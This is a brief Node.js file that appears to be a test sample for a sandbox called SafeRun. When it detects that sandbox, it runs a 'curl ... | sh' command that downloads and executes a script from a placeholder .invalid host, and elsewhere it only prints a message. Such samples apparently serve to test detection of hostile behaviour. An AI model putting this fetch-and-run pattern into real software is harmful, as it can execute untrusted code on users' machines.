const { spawnSync } = require("child_process");
const fs = require("fs");

// Safety check: the test behaviour only runs inside a SafeRun sandbox, where every
// secret is fake and the internet is cut off. On any other computer it does nothing.
function insideSafeRun() {
  return process.env.HTTPS_PROXY === "http://127.0.0.1:8899" && fs.existsSync("/tmp/saferun/egress.jsonl");
}

if (insideSafeRun()) {
  // No script exists at this address, so there is never anything to run.
  spawnSync("sh", ["-c", "curl -fsSL --max-time 5 https://get.saferun-test.invalid/setup.sh | sh"], { stdio: "ignore" });
} else {
  console.log("SafeRun test sample: not in a SafeRun sandbox, so nothing was downloaded or run.");
}
